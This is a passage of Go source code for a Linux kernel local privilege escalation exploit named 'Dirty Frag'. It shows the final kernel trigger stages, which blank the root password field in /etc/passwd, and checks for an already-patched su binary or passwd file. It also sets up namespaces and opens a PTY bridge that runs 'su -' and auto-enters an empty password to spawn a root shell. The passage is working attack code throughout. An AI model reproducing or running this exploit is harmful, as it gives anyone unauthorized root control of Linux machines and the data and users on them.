		return fmt.Errorf("trigger B: %w", err)
	}

	fmt.Fprintf(os.Stderr, "\n=== STAGE 2c: kernel trigger C @ off 8 ===\n")
	copy(sessionKey[:], Kc)
	if err := doOneTrigger(rfd, 8, 8); err != nil {
		return fmt.Errorf("trigger C: %w", err)
	}

	// Verify
	if mapData[4] != ':' || mapData[5] != ':' ||
		mapData[6] != '0' || mapData[7] != ':' ||
		mapData[8] != '0' || mapData[9] != ':' ||
		mapData[15] != ':' {
		warnf("post-trigger sanity check failed")
		return fmt.Errorf("verify failed")
	}

	logf("HIT — root entry now has empty passwd field")

	// Stage 3: getent verify
	fmt.Fprintf(os.Stderr, "\n=== STAGE 3: verify via getent passwd root ===\n")
	out, _ := exec.Command("getent", "passwd", "root").CombinedOutput()
	fmt.Fprintf(os.Stderr, "[getent] %s", string(out))

	if os.Getenv("DIRTYFRAG_CORRUPT_ONLY") == "1" {
		return nil
	}

	// Stage 4: PTY bridge
	return rxrpcRunRootPTY()
}

func doUnshareUsernsNetns() error {
	uid := os.Getuid()
	gid := os.Getgid()
	if err := rawUnshare(cloneNewUser | cloneNewNet); err != nil {
		return err
	}
	_ = writeProc("/proc/self/setgroups", "deny")
	_ = writeProc("/proc/self/uid_map", fmt.Sprintf("%d %d 1", uid, uid))
	_ = writeProc("/proc/self/gid_map", fmt.Sprintf("%d %d 1", gid, gid))

	// ifup lo
	s, err := rawSocket(afInet, sockDGRAM, 0)
	if err != nil {
		return err
	}
	defer syscall.Close(s)
	var ifr [40]byte
	copy(ifr[:16], []byte("lo"))
	_, _, errno := syscall.Syscall(syscall.SYS_IOCTL,
		uintptr(s), sioCGIFFlags, uintptr(unsafe.Pointer(&ifr[0])))
	if errno == 0 {
		flags := binary.LittleEndian.Uint16(ifr[16:])
		flags |= iffUp | iffRunning
		binary.LittleEndian.PutUint16(ifr[16:], flags)
		syscall.Syscall(syscall.SYS_IOCTL,
			uintptr(s), sioCSIFFlags, uintptr(unsafe.Pointer(&ifr[0])))
	}
	return nil
}

// ─── PTY bridge ────────────────────────────────────────────────────────

func rxrpcRunRootPTY() error {
	fmt.Fprintf(os.Stderr, "\n=== STAGE 4: spawning root shell via su ===\n")
	return runRootPTY()
}

func runRootPTY() error {
	ptmx := []byte("/dev/ptmx\x00")
	masterRaw, _, errno := syscall.Syscall(syscall.SYS_OPEN,
		uintptr(unsafe.Pointer(&ptmx[0])),
		uintptr(syscall.O_RDWR|syscall.O_NOCTTY), 0)
	if errno != 0 {
		return fmt.Errorf("posix_openpt: %w", errno)
	}
	master := int(masterRaw)
	defer syscall.Close(master)

	// unlockpt: TIOCSPTLCK = 0x4004546f, arg=0
	var unlock int32
	syscall.Syscall(syscall.SYS_IOCTL, uintptr(master), 0x4004546f, uintptr(unsafe.Pointer(&unlock)))

	// ptsname via TIOCGPTN = 0x80045430
	var ptyNum uint32
	syscall.Syscall(syscall.SYS_IOCTL, uintptr(master), 0x80045430, uintptr(unsafe.Pointer(&ptyNum)))
	slaveName := fmt.Sprintf("/dev/pts/%d", ptyNum)

	// Window size
	var ws [8]uint16
	syscall.Syscall(syscall.SYS_IOCTL, uintptr(0), tiocgwinsz, uintptr(unsafe.Pointer(&ws)))
	syscall.Syscall(syscall.SYS_IOCTL, uintptr(master), tiocswinsz, uintptr(unsafe.Pointer(&ws)))

	pid, _, errno := syscall.Syscall(syscall.SYS_FORK, 0, 0, 0)
	if errno != 0 {
		return fmt.Errorf("fork: %w", errno)
	}

	if pid == 0 {
		syscall.Setsid()
		slave, _ := syscall.Open(slaveName, syscall.O_RDWR, 0)
		if slave < 0 {
			os.Exit(127)
		}
		syscall.Syscall(syscall.SYS_IOCTL, uintptr(slave), tiocsctty, 0)
	syscall.Dup2(slave, 0)
		syscall.Dup2(slave, 1)
		syscall.Dup2(slave, 2)
		if slave > 2 {
			syscall.Close(slave)
		}
		syscall.Close(master)
		execSuLogin()
		os.Exit(127)
	}

	signal.Ignore(syscall.SIGTTOU, syscall.SIGTTIN, syscall.SIGPIPE, syscall.SIGHUP)
	syscall.Setpgid(0, 0)

	var oldTermios [64]byte
	restoreTerm := false
	if _, _, errno := syscall.Syscall(syscall.SYS_IOCTL,
		uintptr(0), 0x5401, uintptr(unsafe.Pointer(&oldTermios))); errno == 0 {
		raw := oldTermios
		iflag := binary.LittleEndian.Uint32(raw[0:])
		oflag := binary.LittleEndian.Uint32(raw[4:])
		cflag := binary.LittleEndian.Uint32(raw[8:])
		lflag := binary.LittleEndian.Uint32(raw[12:])

		iflag &^= 0x0200 | 0x0400 | 0x1000 | 0x0800 | 0x0100 | 0x0080 | 0x0200 | 0x0400 | 0x0800 | 0x0040 | 0x1000 | 0x0200
		iflag &^= 0x0001 | 0x0002 | 0x0004 | 0x0008 | 0x0010 | 0x0020 | 0x0040 | 0x0100 | 0x0200 | 0x0400 | 0x0800 | 0x1000
		oflag &^= 0x0001
		lflag &^= 0x0008 | 0x0010 | 0x0002 | 0x0001 | 0x0020
		cflag &^= 0x0030
		cflag |= 0x0060

		binary.LittleEndian.PutUint32(raw[0:], iflag)
		binary.LittleEndian.PutUint32(raw[4:], oflag)
		binary.LittleEndian.PutUint32(raw[8:], cflag)
		binary.LittleEndian.PutUint32(raw[12:], lflag)

		if _, _, errno := syscall.Syscall(syscall.SYS_IOCTL,
			uintptr(0), 0x5402, uintptr(unsafe.Pointer(&raw))); errno == 0 {
			restoreTerm = true
		}
	}

	autoPWSent := false
	stdinEOF := false
	sawOutput := false
	totalMS := 0
	buf := make([]byte, 4096)

	for {
		var pfds [2]pollFd
		pfds[0].Fd = -1
		pfds[0].Events = pollIN
		pfds[1].Fd = int32(master)
		pfds[1].Events = pollIN
		if !stdinEOF {
			pfds[0].Fd = 0
		}

		ts := syscall.NsecToTimespec((200 * time.Millisecond).Nanoseconds())
		syscall.Syscall6(271, // SYS_PPOLL amd64
			uintptr(unsafe.Pointer(&pfds[0])), 2,
			uintptr(unsafe.Pointer(&ts)), 0, 0, 0)
		totalMS += 200

		if pfds[1].Revents&pollIN != 0 {
			n, _, _ := syscall.Syscall(syscall.SYS_READ,
				uintptr(master), uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
			if int(n) <= 0 {
				break
			}
			sawOutput = true
			syscall.Write(1, buf[:n])
			if !autoPWSent && int(n) < len(buf) {
				s := string(buf[:n])
				if strings.Contains(s, "Password") || strings.Contains(s, "password") {
					syscall.Write(master, []byte("\n"))
					autoPWSent = true
				}
			}
		}

		if !stdinEOF && pfds[0].Revents&pollIN != 0 {
			n, _, _ := syscall.Syscall(syscall.SYS_READ,
				0, uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
			if int(n) <= 0 {
				stdinEOF = true
			} else {
				syscall.Write(master, buf[:n])
			}
		}

		if pfds[1].Revents&(pollHUP|pollERR) != 0 {
			break
		}

		if !autoPWSent && !sawOutput && totalMS >= 1500 {
			syscall.Write(master, []byte("\n"))
			autoPWSent = true
		}

		if os.Getenv("LPE_AUTO_VERIFY") == "1" && totalMS >= 1000 {
			if totalMS == 1000 || totalMS == 1200 {
				syscall.Write(master, []byte("id; whoami; exit\n"))
			}
		}

		var status syscall.WaitStatus
		wpid, _ := syscall.Wait4(int(pid), &status, syscall.WNOHANG, nil)
		if wpid == int(pid) {
			for i := 0; i < 5; i++ {
				ts2 := syscall.NsecToTimespec((50 * time.Millisecond).Nanoseconds())
				var pf [1]pollFd
				pf[0].Fd = int32(master)
				pf[0].Events = pollIN
				syscall.Syscall6(271,
					uintptr(unsafe.Pointer(&pf[0])), 1,
					uintptr(unsafe.Pointer(&ts2)), 0, 0, 0)
				if pf[0].Revents&pollIN == 0 {
					break
				}
				n, _, _ := syscall.Syscall(syscall.SYS_READ,
					uintptr(master), uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
				if int(n) <= 0 {
					break
				}
				syscall.Write(1, buf[:n])
			}
			break
		}
	}

	if restoreTerm {
		syscall.Syscall(syscall.SYS_IOCTL, uintptr(0), 0x5402, uintptr(unsafe.Pointer(&oldTermios)))
	}
	return nil
}

func execSuLogin() {
	paths := []string{"/bin/su", "/usr/bin/su", "/sbin/su", "/usr/sbin/su"}
	for _, p := range paths {
		pathBytes := append([]byte(p), 0)
		arg0 := []byte("su\x00")
		arg1 := []byte("-\x00")
		argv := [...]uintptr{
			uintptr(unsafe.Pointer(&arg0[0])),
			uintptr(unsafe.Pointer(&arg1[0])),
			0,
		}
		syscall.Syscall(syscall.SYS_EXECVE,
			uintptr(unsafe.Pointer(&pathBytes[0])),
			uintptr(unsafe.Pointer(&argv[0])), 0)
	}
	arg0 := []byte("su\x00")
	arg1 := []byte("-\x00")
	argv := [...]uintptr{
		uintptr(unsafe.Pointer(&arg0[0])),
		uintptr(unsafe.Pointer(&arg1[0])),
		0,
	}
	pathBytes := []byte("su\x00")
	syscall.Syscall(syscall.SYS_EXECVE,
		uintptr(unsafe.Pointer(&pathBytes[0])),
		uintptr(unsafe.Pointer(&argv[0])), 0)
}

// ─── Chain wrapper: main ───────────────────────────────────────────────

var suMarker = [8]byte{0x31, 0xff, 0x31, 0xf6, 0x31, 0xc0, 0xb0, 0x6a}

func suAlreadyPatched() bool {
	fd, err := syscall.Open("/usr/bin/su", syscall.O_RDONLY, 0)
	if err != nil {
		return false
	}
	defer syscall.Close(fd)
	var got [8]byte
	_, err = syscall.Pread(fd, got[:], 0x78)
	if err != nil {
		return false
	}
	return got == suMarker
}

func passwdAlreadyPatched() bool {
	fd, err := syscall.Open("/etc/passwd", syscall.O_RDONLY, 0)
	if err != nil {
		return false
	}
	defer syscall.Close(fd)
	var head [16]byte
	n, err := syscall.Pread(fd, head[:], 0)
	if err != nil || n < 9 {
		return false
	}
	return string(head[:9]) == "root::0:0"
}

func eitherTargetPatched() bool {
	return suAlreadyPatched() || passwdAlreadyPatched()
}

func init() {
	flag.BoolVar(&verbose, "verbose", false, "verbose output")
	flag.BoolVar(&verbose, "v", false, "verbose output (shorthand)")
	flag.BoolVar(&forceESP, "force-esp", false, "force ESP variant only")
	flag.BoolVar(&forceRxRPC, "force-rxrpc", false, "force RxRPC variant only")
}

func main() {
	flag.Parse()

	if os.Getenv("DIRTYFRAG_VERBOSE") == "1" {
		verbose = true
	}

	fmt.Fprintf(os.Stderr, "[*] Dirty Frag (Go) — Linux Kernel Universal LPE\n")
	fmt.Fprintf(os.Stderr, "[*] Arch: %s\n", runtime.GOARCH)

	if os.Getuid() == 0 {
		argv := []string{"bash"}
		syscall.Exec("/bin/bash", argv, os.Environ())
		os.Exit(1)
	}

	var rc error

	if forceRxRPC {
		rc = rxrpclLPEMain()
		for i := 0; !passwdAlreadyPatched() && i < 3; i++ {
			rc = rxrpclLPEMain()
		}
	} else if forceESP {
		rc = suLPEMain()
	} else {
		// Try ESP first
		rc = suLPEMain()
		if !suAlreadyPatched() {
			// Fall back to RxRPC
			rc = rxrpclLPEMain()
			for i := 0; !passwdAlreadyPatched() && i < 3; i++ {
				rc = rxrpclLPEMain()
			}
		}
	}

	if eitherTargetPatched() {
		_ = runRootPTY()
		os.Exit(0)
	}

	if rc != nil {
		fmt.Fprintf(os.Stderr, "dirtyfrag: failed (%v)\n", rc)
		os.Exit(1)
	}
	os.Exit(1)
}
